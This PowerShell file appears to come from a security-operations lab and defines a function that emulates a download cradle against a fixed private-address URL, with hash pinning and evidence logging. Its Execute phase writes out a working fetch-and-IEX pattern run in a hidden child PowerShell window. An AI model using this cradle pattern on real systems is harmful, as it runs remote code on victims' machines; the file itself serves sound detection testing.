# Function definitions only. run.ps1 provides the common host guard and logging.
function Invoke-DownloadCradleVariant {
    [CmdletBinding()]
    param([Parameter(Mandatory)][string]$CradleUrl,
          [ValidateSet('Preflight','Execute')][string]$Phase = 'Preflight')
    . "$PSScriptRoot\cradle_helpers.ps1"
    $uri = [uri]$CradleUrl
    if ($CradleUrl -cne 'http://192.168.53.1:8080/sample_payload.ps1') {
        throw 'REFUSING: only http://192.168.53.1:8080/sample_payload.ps1 is allowed.'
    }
    $marker = 'SOC_LAB_DOWNLOAD_CRADLE_V1'
    $runId = [guid]::NewGuid().ToString('N')
    $evidence = Join-Path $script:LabLogDir "cradle-$runId"
    New-Item -ItemType Directory -Path $evidence | Out-Null
    $record = [ordered]@{ RunId=$runId; Phase=$Phase; StartUtc=[DateTime]::UtcNow.ToString('o');
        EndUtc=$null; Host=$env:COMPUTERNAME; Url=$CradleUrl; Marker=$marker;
        Evidence=$evidence; Result='STARTED'; Sha256=$null }
    Write-LabLog "START download_cradle phase=$Phase host=$env:COMPUTERNAME url=$CradleUrl marker=$marker evidence=$evidence"
    try {
        $expected = (Get-FileHash (Join-Path $PSScriptRoot '..\payloads\sample_payload.ps1') -Algorithm SHA256).Hash
        $record.Sha256 = $expected
        if ($Phase -eq 'Preflight') {
            $bytes = Get-LabCradleBytes -Uri $uri
            $path = Join-Path $evidence 'downloaded-payload.ps1'
            [IO.File]::WriteAllBytes($path, $bytes)
            if ((Get-FileHash $path -Algorithm SHA256).Hash -ne $expected) { throw 'Payload hash differs from local reviewed payload.' }
            Get-Content $path
            $record.Result = 'HTTP_AND_HASH_OK_NOT_EXECUTED'
        } else {
            # Plain -Command: separates download behavior from EncodedCommand detection.
            # Child downloads again, rejects redirects, pins content before IEX.
            $helper = Join-Path $PSScriptRoot 'cradle_helpers.ps1'
            $code = @'
$ErrorActionPreference='Stop'; . '__HELPER__'; $bytes=Get-LabCradleBytes -Uri ([uri]'__URL__'); $sha=[Security.Cryptography.SHA256]::Create(); try { $hash=[BitConverter]::ToString($sha.ComputeHash($bytes)).Replace('-','') } finally { $sha.Dispose() }; if($hash -ne '__HASH__'){throw 'Hash mismatch'}; IEX ([Text.Encoding]::UTF8.GetString($bytes))
'@
            $code = $code.Replace('__HELPER__', $helper.Replace("'","''")).Replace('__URL__',$CradleUrl).Replace('__HASH__',$expected)
            $stdout = Join-Path $evidence 'stdout.log'
            $stderr = Join-Path $evidence 'stderr.log'
            $child = Start-Process powershell.exe -ArgumentList @('-NoProfile','-NonInteractive','-Command',('"' + $code + '"')) -Wait -PassThru -RedirectStandardOutput $stdout -RedirectStandardError $stderr -WindowStyle Hidden
            $output = Get-Content $stdout -Raw
            if ($child.ExitCode -ne 0 -or $output -notmatch [regex]::Escape($marker) -or $output -notmatch [regex]::Escape($env:COMPUTERNAME)) {
                throw "Child failed or marker/hostname missing. Inspect $evidence"
            }
            Write-Host $output
            $record.Result = 'MARKER_AND_HOSTNAME_OBSERVED_LOCALLY'
        }
    } catch { $record.Result='FAILED'; throw }
    finally {
        $record.EndUtc=[DateTime]::UtcNow.ToString('o')
        $record | ConvertTo-Json | Set-Content (Join-Path $evidence 'run.json') -Encoding UTF8
        Write-LabLog "END download_cradle result=$($record.Result) evidence=$evidence"
    }
}
